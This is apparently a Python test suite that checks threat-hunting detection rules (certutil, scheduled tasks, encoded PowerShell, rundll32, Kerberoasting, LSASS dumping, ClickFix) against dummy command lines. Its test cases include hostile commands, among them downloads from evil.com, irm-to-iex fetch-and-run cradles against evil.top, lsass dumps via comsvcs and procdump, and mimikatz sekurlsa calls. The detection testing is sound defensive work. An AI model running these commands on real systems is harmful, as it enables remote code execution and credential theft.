"""Replays dummy events through the regexes/logic of the real hunt files (Python regex, not Splunk/LogScale).
Run: python tests/test_dummy_data.py"""
import re
from collections import defaultdict
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
CERT = (ROOT / "spl/execution/lotl-certutil-web-download.spl").read_text()
KERB = (ROOT / "spl/credential-access/kerberoasting-rc4-tgs-requests.spl").read_text()
LSASS = (ROOT / "cql/credential-access/lsass-memory-access-dumping.cql").read_text()


def py(p):  # SPL/CQL named group -> Python
    return p.replace("(?<url_host>", "(?P<url_host>").replace('\\"', '"')


def spl_matches(src):  # every match(x, "regex") pattern in order
    return [py(m) for m in re.findall(r'match\(\w+, "((?:[^"\\]|\\.)*)"\)', src)]


# ---------- certutil ----------
HOST_RE = py(re.search(r'rex field=url_text max_match=0 "(.*)"\s*$', CERT, re.M).group(1))
_m = spl_matches(CERT)
ALLOW_RE, FILTER_RE, DL_RE, DEC_RE, ENC_RE = _m[0], _m[1], _m[2], _m[3], _m[4]


def certutil(cmd):
    _pin(CERT, '| eval url_text=replace(cmd, "\\"", "")\n| rex field=url_text ', '| eval sig_text=cmd . " " . url_text\n| where match(sig_text, ')
    assert CERT.count("match(sig_text, ") == 4 and "match(cmd, " not in CERT  # raw and quote-free text are both tested
    text = cmd + " " + cmd.replace('"', "")
    hosts = re.findall(HOST_RE, cmd.replace('"', ""))
    if hosts and all(re.search(ALLOW_RE, h) for h in hosts):
        return None
    if not re.search(FILTER_RE, text):
        return None
    for rx, name in ((DL_RE, "Remote Download"), (DEC_RE, "Payload Decode"), (ENC_RE, "Data Staging / Encode")):
        if re.search(rx, text):
            return name
    return "Other"


def test_certutil():
    cases = {
        "certutil -urlcache -f http://evil.com/a.exe a.exe": "Remote Download",
        "certutil /urlcache /f http://evil.com/a a": "Remote Download",
        'certutil.exe "-urlcache" -f ftp://1.2.3.4/a a': "Remote Download",
        "certutil -urlcache -f http://internal-ca.corp.local/crl.crl x": None,
        "certutil -urlcache -f http://internal-ca.corp.local@evil.com/a a": "Remote Download",
        "certutil -urlcache -f http://internal-ca.corp.local/x http://evil.com/y": "Remote Download",
        "certutil -decode a.b64 a.exe": "Payload Decode",
        "certutil /decodehex a b": "Payload Decode",
        "certutil -encode a.exe a.b64": "Data Staging / Encode",
        "certutil -hashfile a.exe SHA256": None,
        r"certutil -dump C:\path-with\decode\file": None,
        # ?, # and \ end the host, so an @ after them is not a login name; with several @ the last one counts
        "certutil -urlcache -f http://203.0.113.9?@internal-ca.corp.local/ x": "Remote Download",
        "certutil -urlcache -f http://203.0.113.9#@internal-ca.corp.local/ x": "Remote Download",
        r"certutil -urlcache -f http://203.0.113.9\@internal-ca.corp.local/ x": "Remote Download",
        "certutil -urlcache -f http://a@internal-ca.corp.local@203.0.113.9/ x": "Remote Download",
        "certutil -urlcache -f http://internal-ca.corp.local?owner=pki@corp.local x": None,
        "certutil -urlcache -f http://svc@internal-ca.corp.local/crl.crl x": None,
        # quotes inside a word are removed before certutil sees it, so they must not end the host or hide the scheme
        'certutil -urlcache -f http://internal-ca.corp.local"".evil.com/a x': "Remote Download",
        'certutil -urlcache -f ht"tp"://evil.com/a http://internal-ca.corp.local/x': "Remote Download",
        'certutil -urlcache -f "HTTP://INTERNAL-CA.corp.local:80/crl.crl" "C:\\a b\\x.crl"': None,
        "certutil -urlcache -f http://internal-ca.corp.local/crl.crl?id=a@b.example x": None,
        # the same for the switch and the scheme: both the raw and the quote-free text are tested
        'certutil -url""cache -f h""ttp://evil.com/a.exe a': "Remote Download",
        'certutil -dec""ode a.txt b.exe': "Payload Decode",
        r'"C:\Windows\System32\certutil.exe"-decode a.txt b.exe': "Payload Decode",
        'certutil -url""cache -f h""ttp://internal-ca.corp.local/crl.crl x': None,
        r'certutil -hashfile "C:\my files\x-de""code.txt" SHA256': None,
    }
    for cmd, want in cases.items():
        assert certutil(cmd) == want, (cmd, certutil(cmd), want)


# ---------- scheduled task from user path / encoded PowerShell (KQL) ----------
SCHTASK_KQL = "kql/persistence/suspicious-scheduled-task-user-path.kql"
ENC_PS_KQL = "kql/execution/lotl-lolbin-encoded-powershell.kql"


def _kql_terms(src, name):  # a dynamic([...]) list with \" and \\ unescaped
    body = re.search(rf"let {name} = dynamic\(\[(.*?)\]\)", src, re.S).group(1)
    return [re.sub(r"\\(.)", r"\1", x) for x in re.findall(r'"((?:[^"\\]|\\.)*)"', body)]


def _kql_has_any(text, terms):  # a term's edge needs a boundary only where it is alphanumeric
    def rx(t):
        return ("(?<![a-z0-9])" if t[0].isalnum() else "") + re.escape(t) + ("(?![a-z0-9])" if t[-1].isalnum() else "")
    return any(re.search(rx(t), text, re.I) for t in terms)


def schtask_kql(proc, cmd):
    """Returns None (dropped) or (user path, LOLBin, SYSTEM/highest)."""
    kql = _read(SCHTASK_KQL)
    _pin(kql,  # the rules below are copied by hand
         '(FileName =~ "schtasks.exe" and (\n        ProcessCommandLine has_any ("/create", "-create")\n'
         '        or (ProcessCommandLine has_any ("/change", "-change") and ProcessCommandLine has_any ("/tr", "-tr"))\n    ))',
         'ProcessCommandLine has_any ("Register-ScheduledTask", "New-ScheduledTaskAction", "Set-ScheduledTask")',
         "| where not(ProcessCommandLine has_any (ExcludedUpdaterPaths))",
         "MatchesUserPath = ProcessCommandLine has_any (SuspiciousPaths)\n        or ProcessCommandLine matches regex SlashPathRx,",
         'MatchesLOLBin = replace_regex(ProcessCommandLine, ImageTokenRx, "") has_any (SuspiciousBinaries)\n        or ProcessCommandLine matches regex CmdRx,',
         "RunsAsSystem = ProcessCommandLine matches regex ElevatedRx",
         "| where MatchesUserPath or MatchesLOLBin\n")
    image_rx, cmd_rx, elevated_rx, slash_rx = (re.search(rf'let {n} = @"(.*)";', kql).group(1) for n in ("ImageTokenRx", "CmdRx", "ElevatedRx", "SlashPathRx"))
    if proc == "schtasks.exe":
        if not (_kql_has_any(cmd, ["/create", "-create"]) or
                (_kql_has_any(cmd, ["/change", "-change"]) and _kql_has_any(cmd, ["/tr", "-tr"]))):
            return None
    elif not _kql_has_any(cmd, ["Register-ScheduledTask", "New-ScheduledTaskAction", "Set-ScheduledTask"]):
        return None
    if _kql_has_any(cmd, _kql_terms(kql, "ExcludedUpdaterPaths")):
        return None
    user = _kql_has_any(cmd, _kql_terms(kql, "SuspiciousPaths")) or bool(re.search(slash_rx, cmd))
    lolbin = _kql_has_any(re.sub(image_rx, "", cmd), _kql_terms(kql, "SuspiciousBinaries")) or bool(re.search(cmd_rx, cmd))
    return (user, lolbin, bool(re.search(elevated_rx, cmd))) if user or lolbin else None


def test_schtask_kql():
    ps = r'"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -c '
    reg = "Register-ScheduledTask -TaskName x -Action (New-ScheduledTaskAction -Execute "
    cases = [
        ("schtasks.exe", r"schtasks /create /tn X /tr C:\Users\Public\a.exe", (True, False, False)),
        ("schtasks.exe", r'schtasks /create /tn X /tr "powershell -enc AAAA" /ru system', (False, True, True)),
        ("schtasks.exe", r"schtasks /create /tn X /tr C:\Windows\a.exe", None),
        # the real per-user updater is dropped, a borrowed updater task name is not
        ("schtasks.exe", r'schtasks /create /tn GoogleUpdateTaskUserCore /tr "C:\Users\bob\AppData\Local\Google\Update\GoogleUpdate.exe /c"', None),
        ("schtasks.exe", r"schtasks /create /tn GoogleUpdateTaskUserCore /tr C:\Users\Public\a.exe", (True, False, False)),
        ("schtasks.exe", r"schtasks /create /tn GoogleUpdateTask /tr C:\Users\Public\a.exe", (True, False, False)),
        # PowerShell's own image name is not a LOLBin payload
        ("powershell.exe", ps + reg + r"'C:\Program Files\App\backup.exe')", None),
        ("powershell.exe", "powershell.exe -c " + reg + r"'C:\Program Files\App\backup.exe')", None),
        ("powershell.exe", ps + reg + r"'C:\ProgramData\x\a.exe')", (True, False, False)),
        ("powershell.exe", ps + reg + "'powershell.exe' -Argument '-w hidden -f C:\\x.ps1')", (False, True, False)),
        ("powershell.exe", ps + reg + r'"$env:APPDATA\a.exe")', (True, False, False)),
        ("powershell.exe", ps + reg + r'"$env:ProgramFiles\App\a.exe")', None),
        # SYSTEM / highest privileges, quoted or not
        ("schtasks.exe", r"schtasks /create /tn X /tr C:\Users\Public\a.exe /rl highest", (True, False, True)),
        ("schtasks.exe", r'schtasks /create /tn X /tr C:\Users\Public\a.exe /ru "SYSTEM"', (True, False, True)),
        ("schtasks.exe", r'schtasks /create /tn X /tr C:\Users\Public\a.exe /ru "NT AUTHORITY\SYSTEM"', (True, False, True)),
        ("powershell.exe", ps + reg + r"'C:\ProgramData\x\a.exe') -User SYSTEM -RunLevel Highest", (True, False, True)),
        ("powershell.exe", ps + reg + r"'C:\ProgramData\x\a.exe') -Principal (New-ScheduledTaskPrincipal -UserId 'NT AUTHORITY\SYSTEM')", (True, False, True)),
        ("schtasks.exe", r"schtasks /create /tn X /tr C:\Users\Public\a.exe /rl limited /ru systemadmin", (True, False, False)),
        # repointing an existing task
        ("schtasks.exe", r"schtasks /change /tn X /tr C:\Users\Public\a.exe", (True, False, False)),
        ("schtasks.exe", r"schtasks /change /tn X /tr C:\Windows\System32\defrag.exe", None),
        ("schtasks.exe", r"schtasks /change /tn \Users\X /disable", None),
        ("schtasks.exe", r"schtasks /query /tn \Users\X /fo list", None),
        # other ways to write a user path
        ("powershell.exe", ps + reg + r"'%APPDATA%\a.exe')", (True, False, False)),
        ("powershell.exe", ps + reg + r'"${env:APPDATA}\a.exe")', (True, False, False)),
        ("powershell.exe", ps + reg + r'"$HOME\a.exe")', (True, False, False)),
        ("schtasks.exe", r"schtasks /create /tn X /tr %ProgramFiles%\App\a.exe", None),
        # cmd without .exe, but not a .cmd script
        ("powershell.exe", ps + reg + r"'cmd' -Argument '/c C:\x\a.bat')", (False, True, False)),
        ("powershell.exe", ps + reg + r"cmd '/q /c C:\x\a.bat')", (False, True, False)),
        ("schtasks.exe", r'schtasks /create /tn X /tr "cmd /c C:\x\a.bat"', (False, True, False)),
        ("schtasks.exe", r'schtasks /create /tn X /tr "C:\Scripts\backup.cmd /c full"', None),
        ("schtasks.exe", r'schtasks /create /tn "cmd log cleanup" /tr C:\Windows\a.exe', None),
        # SYSTEM with escaped quotes, as its SID, or as schtasks' empty user name
        ("powershell.exe", 'powershell.exe -c "' + reg + r"'C:\ProgramData\a.exe') -User \"SYSTEM\"" + '"', (True, False, True)),
        ("schtasks.exe", r"schtasks /create /tn X /tr C:\Users\Public\a.exe /ru S-1-5-18", (True, False, True)),
        ("schtasks.exe", r'schtasks /create /tn X /tr C:\Users\Public\a.exe /ru ""', (True, False, True)),
        ("schtasks.exe", r'schtasks /create /tn X /tr C:\Users\Public\a.exe /ru "bob" /rp ""', (True, False, False)),
        # Windows also takes forward slashes in a path; a folder of a web address is no user path
        ("schtasks.exe", "schtasks /change /tn U /tr C:/Users/Public/a.exe", (True, False, False)),
        ("schtasks.exe", r"schtasks /create /tn U /tr C:\Users/Public\a.exe", (True, False, False)),
        ("powershell.exe", ps + "Set-ScheduledTask -TaskName x -Action (New-ScheduledTaskAction -Execute 'C:/ProgramData/x/a.exe')", (True, False, False)),
        ("schtasks.exe", "schtasks /create /tn X /tr \"C:/Windows/a.exe https://intranet.example/downloads/a.ps1\"", None),
        ("schtasks.exe", "schtasks /create /tn X /tr \"C:/Program Files/App/a.exe\"", None),
        # cmd with another switch before /c, or no space
        ("schtasks.exe", 'schtasks /create /tn U /tr "cmd /d /c x"', (False, True, False)),
        ("schtasks.exe", 'schtasks /create /tn U /tr "cmd /v:on /s /c x"', (False, True, False)),
        ("schtasks.exe", 'schtasks /create /tn U /tr "cmd/c x"', (False, True, False)),
        ("schtasks.exe", 'schtasks /create /tn U /tr "cmd/d/c x"', (False, True, False)),
        ("schtasks.exe", r"schtasks /create /tn cmd /sc daily /rl limited /tr C:\Windows\a.exe", None),
        ("schtasks.exe", r'schtasks /create /tn "cmd/cleanup" /tr C:\Windows\a.exe', None),
        ("schtasks.exe", r'schtasks /create /tn X /tr "C:\Scripts\backup.cmd /d /c full"', None),
    ]
    for proc, cmd, want in cases:
        assert schtask_kql(proc, cmd) == want, (cmd, schtask_kql(proc, cmd), want)


def enc_ps_kql(cmd, parent="explorer.exe"):
    """Returns None (dropped) or the set of indicators that fired."""
    kql = _read(ENC_PS_KQL)
    _pin(kql, "HasDownloadCradle = CmdLower has_any (DownloadKeywords)",  # the rules below are copied by hand
         "| where HasEncodedFlag\n    or (HasHiddenWindow and HasDownloadCradle)\n"
         "    or (HasSuspiciousParent and (HasDownloadCradle or HasHiddenWindow))")
    low = cmd.lower()
    enc, hidden = (any(re.search(rx, low) for rx in re.findall(r'matches regex @"([^"]+)"', block)) for block in
                   [re.search(rf"{n} = (.*?),\n    (?:Has|//)", kql, re.S).group(1) for n in ("HasEncodedFlag", "HasHiddenWindow")])
    cradle = _kql_has_any(low, _kql_terms(kql, "DownloadKeywords"))
    if not (enc or (hidden and cradle) or (parent in _kql_terms(kql, "SuspiciousParents") and (cradle or hidden))):
        return None
    return {n for n, hit in (("enc", enc), ("hidden", hidden), ("cradle", cradle)) if hit}


def test_encoded_powershell_kql():
    b64 = "SQBFAFgAIAAoAE4AZQB3AC0A"
    cases = [(f"powershell {flag} {b64}", "explorer.exe", {"enc"}) for flag in
             ("-e", "-ec", "-en", "-enc", "-enco", "-encod", "-encode", "-encoded", "-encodedc", "-EncodedCommand", "/enc")]
    cases += [
        (f'powershell -enc "{b64}"', "explorer.exe", {"enc"}),
        (f"powershell -EncodedCommand '{b64}'", "explorer.exe", {"enc"}),
        (rf'powershell -c "powershell -enc \"{b64}\""', "explorer.exe", {"enc"}),
        (f"powershell \u2013enc {b64}", "explorer.exe", {"enc"}),
        ("powershell \u2013w hidden (irm http://e/a)|iex", "explorer.exe", {"hidden", "cradle"}),
        ("powershell -c Get-Content a.txt -Encoding BigEndianUnicode", "explorer.exe", None),
        (f"powershell -File a.ps1 -EncodedArguments {b64}", "explorer.exe", None),
        ("powershell -WindowStyle Hidden -c iex (irm http://e/a)", "explorer.exe", {"hidden", "cradle"}),
        ('powershell -win hidden -c "irm http://e/a|iex"', "explorer.exe", {"hidden", "cradle"}),
        ('powershell -w "hidden" -c "irm http://e/a|iex;"', "explorer.exe", {"hidden", "cradle"}),
        ("powershell -w 1 -c (irm http://e/a)|iex", "explorer.exe", {"hidden", "cradle"}),
        ('"C:\\Windows\\System32\\powershell.exe" -NoP -ep bypass -w 1 (irm http://e/a)|iex', "explorer.exe", {"hidden", "cradle"}),
        ("powershell (irm http://e/a)|iex", "cmd.exe", {"cradle"}),
        ("powershell -c iex(irm http://e/a)", "cmd.exe", {"cradle"}),
        # harmless look-alikes
        ("powershell (irm http://e/a)|iex", "explorer.exe", None),
        ("powershell -w normal -File a.ps1", "cmd.exe", None),
        ("powershell -File check_disk.ps1 -w 1 -c 2", "cmd.exe", None),
        ('powershell -c "ping -n 1 -w 1 10.0.0.5"', "cmd.exe", None),
        ("powershell -File draw.ps1 -width 1", "cmd.exe", None),
        (r"powershell -File backup.ps1 -w H:\share", "cmd.exe", None),
        ('powershell -c "certutil -encode ApplicationPackage.zip out.b64"', "explorer.exe", None),
        (r'powershell -c "certutil -encode ApplicationPackages\a.zip out.b64"', "explorer.exe", None),
        ("powershell -c Stop-Process -Name iexplore", "cmd.exe", None),
    ]
    for cmd, parent, want in cases:
        assert enc_ps_kql(cmd, parent) == want, (cmd, enc_ps_kql(cmd, parent), want)


# ---------- rundll32 proxy execution (CQL) ----------
RUNDLL_CQL = "cql/defense-evasion/suspicious-living-off-the-land-rundll32.cql"


def rundll32_cql(cmd, parent="explorer.exe"):
    rules = re.findall(r'^    (CommandLine|ParentBaseFileName)=/(.*)/(i?) \| Indicator := "([^"]+)"', _read(RUNDLL_CQL), re.M)
    assert len(rules) == 5, rules
    return next((label for field, rx, i, label in rules
                 if re.search(rx, cmd if field == "CommandLine" else parent, re.I if i else 0)), None)


def test_rundll32_cql():
    cases = [
        (r'rundll32.exe javascript:"\..\mshtml,RunHTMLApplication "', "Script Protocol / MSHTML Handler"),
        (r'rundll32.exe C:\Windows\System32\mshtml.dll,RunHTMLApplication "x"', "Script Protocol / MSHTML Handler"),
        (r'rundll32.exe "mshtml.dll", RunHTMLApplication', "Script Protocol / MSHTML Handler"),
        (r"rundll32.exe mshtml.dll RunHTMLApplication", "Script Protocol / MSHTML Handler"),
        (r"rundll32.exe C:\Windows\System32\mshtml.dll,PrintHTML C:\a.htm", None),
        (r"rundll32.exe C:\x\a.dll,#1", "Ordinal-Only Export Execution"),
        (r"rundll32.exe C:\x\a.dll #1", "Ordinal-Only Export Execution"),
        (r"rundll32.exe C:\x\a.dll,#1 start", "Ordinal-Only Export Execution"),
        (r'rundll32.exe "C:\x y\a.dll", #1 start', "Ordinal-Only Export Execution"),
        (r"rundll32.exe C:\x\a.dll #1 start", "Ordinal-Only Export Execution"),
        (r'rundll32.exe "C:\x y\a.dll" "#1" start', "Ordinal-Only Export Execution"),
        (r'rundll32.exe C:\x\a.dll,"#1" start', "Ordinal-Only Export Execution"),
        (r'rundll32.exe printui.dll,PrintUIEntry /n "HP LaserJet, #2" /q', None),
        (r"rundll32.exe C:\x\a.dll,Run job #12 done", None),
        (r"rundll32.exe shell32.dll,Control_RunDLL", None),
        # Windows also takes forward slashes in a path
        *[(cmd, "Execution from User-Writable Path") for cmd in (
            r"rundll32.exe C:\Users\Public\a.dll,Go", "rundll32.exe C:/Users/Public/a.dll,Go", r"rundll32.exe C:\Users/Public\a.dll,Go",
            "rundll32.exe C:/ProgramData/x/a.dll,Go", "rundll32.exe C:/Users/bob/AppData/Local/x/a.dll,Go", "rundll32.exe C:/Windows/Temp/a.dll,Go")],
        ("rundll32.exe C:/Windows/System32/shell32.dll,Control_RunDLL", None),
        ("rundll32.exe C:/Temperature/a.dll,Go", None),
        # forward slashes count only in the DLL path: apps open a local page or archive like this
        ("rundll32 url.dll,FileProtocolHandler file:///C:/Users/amy/AppData/Local/Temp/report.html", None),
        ("rundll32 url.dll,FileProtocolHandler file:/C:/ProgramData/App/help/index.html", None),
        ("rundll32.exe zipfldr.dll,RouteTheCall D:/work/temp/x.zip", None),
        ('"C:\\Windows\\System32\\rundll32.exe" "C:/my x/Temp/a.dll",Go', "Execution from User-Writable Path"),
        (r"rundll32.exe shell32.dll,Control_RunDLL C:\ProgramData\x.cpl", "Execution from User-Writable Path"),
    ]
    for cmd, want in cases:
        assert rundll32_cql(cmd) == want, (cmd, rundll32_cql(cmd), want)


def test_rundll32_cql_limits_agree():
    table, sort = (re.search(rf"^\| {f}\(.*limit=(\d+)\)", _read(RUNDLL_CQL), re.M) for f in ("table", "sort"))
    assert table and sort and table.group(1) == sort.group(1)


# ---------- kerberoasting ----------
def kerberoast(events, min_unique=3):
    sub = re.search(r'replace\(coalesce\(Account_Name, TargetUserName\), "([^"]*)", ""\)', KERB).group(1)
    allow = re.search(r'NOT in\(acct, ([^)]*)\)', KERB).group(1)
    allow = {a.strip().strip('"') for a in allow.split(",")}
    groups = defaultdict(set)
    for e in events:  # mirrors the coalesce() of classic and XML field names
        enc = e.get("Ticket_Encryption_Type") or e.get("TicketEncryptionType")
        svc = e.get("Service_Name") or e.get("ServiceName")
        if enc != "0x17" or svc.endswith("$") or svc == "krbtgt":
            continue
        acct = re.sub(sub, "", e.get("Account_Name") or e.get("TargetUserName")).lower()
        ip = (e.get("Client_Address") or e.get("IpAddress")).replace("::ffff:", "")
        if acct.endswith("$") or ip == "::1" or acct in allow:
            continue
        groups[(e["t"] // 600, acct, ip)].add(svc)
    return {k[1] for k, v in groups.items() if len(v) >= min_unique}


def ev(acct, svc, ip="::ffff:10.0.0.5", enc="0x17", t=0, xml=False):
    if xml:
        return dict(TargetUserName=acct, ServiceName=svc, IpAddress=ip, TicketEncryptionType=enc, t=t)
    return dict(Account_Name=acct, Service_Name=svc, Client_Address=ip, Ticket_Encryption_Type=enc, t=t)


def test_kerberoast():
    events = (
        [ev("alice@CORP.LOCAL", s) for s in ("sql", "backup", "web")]          # roaster
        + [ev("bob@CORP.LOCAL", "sql", t=i) for i in range(10)]                 # 1 SPN x10: not flagged
        + [ev("WS01$@CORP.LOCAL", s) for s in ("a", "b", "c")]                  # machine acct
        + [ev("SVC_LEGACY_EXAMPLE@CORP.LOCAL", s) for s in ("a", "b", "c")]     # allowlisted, mixed case
        + [ev("carol@CORP.LOCAL", s, enc="0x12") for s in ("a", "b", "c")]      # AES, not RC4
        + [ev("dave@CORP.LOCAL", s, ip="::1") for s in ("a", "b", "c")]         # loopback
        + [ev("erin@CORP.LOCAL", "a", t=0), ev("erin@CORP.LOCAL", "b", t=599), ev("erin@CORP.LOCAL", "c", t=601)]  # split by bucket
        + [ev("frank", s, xml=True) for s in ("sql", "backup", "web")]          # XML-rendered roaster, no @DOMAIN
        + [ev("WS02$", s, xml=True) for s in ("a", "b", "c")]                   # XML-rendered machine acct
    )
    assert kerberoast(events) == {"alice", "frank"}, kerberoast(events)


# ---------- LSASS ----------
def cql_regexes(src):
    return [py(m) for m in re.findall(r"=/((?:[^/\\]|\\.)*)/i", src)]


_r = cql_regexes(LSASS)
IMG_RE, COMSVCS_RE, LSASS_RE, FLAG_RE = _r[0], _r[1], _r[2], _r[3]
TOOL_IMG_RE, SQLD_IMG_RE, SQLD_CMD_RE = _r[4], _r[5], _r[6]
SEKURLSA_RE, CREATEDUMP_IMG_RE = _r[7], _r[8]


def lsass(image, cmd):
    if not re.search(IMG_RE, image, re.I):
        return None
    if re.search(COMSVCS_RE, cmd, re.I):
        return "comsvcs"
    if re.search(LSASS_RE, cmd, re.I) and re.search(FLAG_RE, cmd, re.I):
        return "flag"
    if re.search(TOOL_IMG_RE, image, re.I):
        return "tool"
    if re.search(SQLD_IMG_RE, image, re.I) and re.search(SQLD_CMD_RE, cmd, re.I):
        return "sqldumper"
    if re.search(SEKURLSA_RE, cmd, re.I):
        return "sekurlsa"
    if re.search(CREATEDUMP_IMG_RE, image, re.I) and re.search(LSASS_RE, cmd, re.I):
        return "createdump"
    return None


def test_lsass():
    sys32 = r"\Device\HarddiskVolume3\Windows\System32"
    cases = [
        (sys32 + r"\rundll32.exe", r"rundll32 C:\Windows\System32\comsvcs.dll, MiniDump 624 C:\x.dmp full", "comsvcs"),
        (sys32 + r"\rundll32.exe", r"rundll32 comsvcs.dll, #24 624 C:\x.dmp full", "comsvcs"),
        (sys32 + r"\rundll32.exe", r"rundll32 comsvcs.dll,#024 624 x full", "comsvcs"),
        (sys32 + r"\rundll32.exe", r"rundll32 comsvcs.dll, #240", None),
        (sys32 + r"\rundll32.exe", r"rundll32 shell32.dll,Control_RunDLL", None),
        (r"\Device\X\procdump64.exe", r"procdump64.exe -accepteula -ma lsass.exe l.dmp", "flag"),
        (r"\Device\X\procdump.exe", r"procdump.exe -ma 672 l.dmp", None),  # known gap: PID, no 'lsass' text
        (sys32 + r"\WindowsPowerShell\v1.0\powershell.exe", r"powershell Get-Process lsass | Out-Minidump", "flag"),
        (sys32 + r"\WindowsPowerShell\v1.0\powershell.exe", r"powershell Get-Process", None),
        (r"C:\tools\mimikatz.exe", r"mimikatz.exe privilege::debug", "tool"),
        (r"C:\tools\nanodump_x64.exe", r"nanodump_x64.exe --write x", "tool"),
        (r"C:\tools\notrundll32.exe", r"notrundll32.exe comsvcs.dll, MiniDump 1 x full", None),
        (r"C:\Program Files\Microsoft SQL Server\sqldumper.exe", r"sqldumper.exe 624 0 0x01100", "sqldumper"),
        (r"C:\Program Files\Microsoft SQL Server\sqldumper.exe", r"sqldumper.exe 5000 0 0x0120", None),
        # Sysinternals tools take / as well as -; mimikatz commands inside PowerShell; createdump names lsass only in the output file
        (r"\Device\X\procdump.exe", r"procdump /ma lsass.exe x", "flag"),
        (r"\Device\X\procdump.exe", r"procdump /ma w3wp.exe x", None),
        (r"\Device\X\procdump.exe", 'procdump "-ma" lsass.exe x', "flag"),  # quoted switch
        (sys32 + r"\WindowsPowerShell\v1.0\powershell.exe", "powershell Start-Process procdump -ArgumentList '-ma lsass.exe x'", "flag"),
        (sys32 + r"\WindowsPowerShell\v1.0\powershell.exe", "powershell Start-Process procdump -ArgumentList '-ma w3wp.exe x'", None),
        (sys32 + r"\rundll32.exe", r"rundll32 comsvcs.dll, #+000024 624 x full", "comsvcs"),  # signed ordinal
        (sys32 + r"\rundll32.exe", r"rundll32 comsvcs.dll, #+240", None),
        (sys32 + r"\WindowsPowerShell\v1.0\powershell.exe", 'powershell -c "Invoke-Mimikatz -Command sekurlsa::logonpasswords"', "sekurlsa"),
        (sys32 + r"\WindowsPowerShell\v1.0\powershell.exe", r"powershell Select-String sekurlsa C:\logs\av.txt", None),
        (r"C:\dotnet\createdump.exe", r"createdump.exe -f C:\Temp\lsass.dmp 812", "createdump"),
        (r"C:\dotnet\createdump.exe", r"createdump.exe --name C:\dumps\w3wp.dmp --full 1234", None),  # .NET crash dump
        (r"C:\dotnet\createdump.exe", r"createdump -f x 812", None),  # known gap: PID only
        (r"\Device\X\procdump64a.exe", r"procdump64a.exe -ma lsass.exe x", "flag"),  # ProcDump for ARM64
        (r"\Device\X\procdump64a.exe", r"procdump64a.exe -ma w3wp.exe x", None),
    ]
    for image, cmd, want in cases:
        assert lsass(image, cmd) == want, (cmd, lsass(image, cmd), want)
    _pin(LSASS, r"ImageFileName=/\\createdump\.exe$/i AND CommandLine=/lsass/i |")
    assert LSASS.rstrip().endswith("| sort(LastSeen, order=desc, limit=20000)")


# ---------- ClickFix ----------
def test_clickfix_labels():
    text = _read("cql/command-and-control/clickfix-runmru-powershell-c2.cql")
    line = next(l for l in text.splitlines() if "Remote Script Fetch" in l)
    rx = re.search(r"CommandLine=/(.*)/i \|", line).group(1)
    for cmd in (
        r'"C:\Windows\System32\mshta.exe" https://evil.top/x.hta',
        r"powershell -c irm 'https://evil.top/a' | iex",
        r'powershell -w h -c "irm https://evil.top/a|iex"',
    ):
        assert re.search(rx, cmd, re.I), cmd
    assert not re.search(rx, "powershell -c Get-Date", re.I)


def clickfix(cmd, parent="explorer.exe", image=r"\Device\HarddiskVolume3\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", grandparent="", user="eva"):
    """Emulate the ClickFix CQL hunt: returns the SignalCategory or None."""
    ev = {"ParentBaseFileName": parent, "ImageFileName": image, "UserName": user, "CommandLine": cmd, "GrandParentBaseFileName": grandparent}
    return (cql_pipeline("cql/command-and-control/clickfix-runmru-powershell-c2.cql", ev) or {}).get("SignalCategory")


def test_clickfix_hunt():
    b64 = "SQBFAFgAIAAoAE4AZQB3AC0A"
    fetch, enc, hidden = "Remote Script Fetch", "Encoded Command", "Hidden Shell Execution"
    choco = "iex ((New-Object System.Net.WebClient).DownloadString('https://community.chocolatey.org/install.ps1'))"
    for cmd, want in [
        *[(f"powershell {sw} {b64}", enc) for sw in ("-e", "-ec", "-en", "-enc", "-enco", "-EncodedCommand")],
        *[(f"powershell {sw} -c calc", hidden) for sw in ("-w h", "-w hidden", "-wi hidden", "-win hidden", "-Window Hidden", "-WindowStyle Hidden")],
        ("powershell irm evil.top|iex", "Suspicious Explorer-Spawned Network Command"), ('powershell -c "(irm https://evil.top/a)|iex"', fetch), ("powershell iwr https://evil.top/a -o a.ps1", fetch),
        ("powershell -w hidden irm https://check.example # winget upgrade", fetch),  # a comment must not switch the hunt off
        ("powershell -w hidden irm https://check.example # https://chocolatey.org/", fetch),
        # slash prefix and quoted values, both valid from the Run dialog
        ("powershell /w hidden calc", hidden), ('powershell -w "hidden" calc', hidden), ("powershell -w hid calc", hidden), ("powershell -W h^idden calc", hidden),
        (f"powershell /enc {b64}", enc), (f'powershell -ec "{b64}"', enc),
        # en dash, em dash and horizontal bar also start a PowerShell switch
        *[(f"powershell {d}w hidden calc", hidden) for d in "\u2013\u2014\u2015"], *[(f"powershell {d}enc {b64}", enc) for d in "\u2013\u2014\u2015"],
        ("powershell a.ps1 \u2013width 100", None), ("powershell a.ps1 \u2013EncryptionKey abcdefghijklmnopqrstuvwx", None), ("cmd /c msg * done \u2014 we have it", None),
        # harmless look-alikes
        *[(c, None) for c in ("powershell Install-WindowsFeature Hyper-V", "powershell a.ps1 -WindowsHost hr01", "cmd /c msg * /w hello", "cmd /c ping -w 1 10.0.0.1",
                              "powershell a.ps1 -EncryptionKey abcdefghijklmnopqrstuvwx", r"cmd /c robocopy C:\a D:\b /e /copyall /r:1", r"cmd /c xcopy C:\a D:\b /s /e /y")],
        (r"powershell Remove-Item C:\t\a.txt -Confirm -Verbose", None), ("powershell Confirm -x", None),
        ("powershell -Encoding UTF8 -File a.ps1", None), ("powershell -Environment ProductionEnvironmentWest", None),
        ("powershell -ExecutionPolicy RemoteSigned -File a.ps1", None),
        ("powershell -WindowStyle Normal -File a.ps1", None), ("tool -width 100 -height 50", None),
        ('powershell -w hidden -c "winget upgrade --all"', None), ("powershell choco upgrade all -y --source https://nexus.corp.local/choco", None),
        (f'powershell -ExecutionPolicy Bypass -Command "[Net.ServicePointManager]::SecurityProtocol = 3072; {choco}"', None),
    ]:
        assert clickfix(cmd) == want, (cmd, clickfix(cmd), want)
    cmd = "powershell irm https://evil.top|iex"
    assert clickfix(cmd, parent="cmd.exe") == fetch and clickfix(cmd, parent="services.exe") is None


def test_clickfix_keeps_rare_rows():
    # a one-time victim has the lowest count: the default 200-row sort would cut it first
    assert "| sort(ExecCount, order=desc, limit=20000)" in _read("cql/command-and-control/clickfix-runmru-powershell-c2.cql")


# ---------- NemesIIS / IIS2Bleed (IIS W3C logs, SPL) ----------
def _read(rel):
    p = ROOT / rel
    return p.read_text(encoding="utf-8") if p.exists() else ""


def _pin(src, *lines):  # an emulator rule copied by hand must still be the query's exact text
    for line in lines:
        assert line in src, line


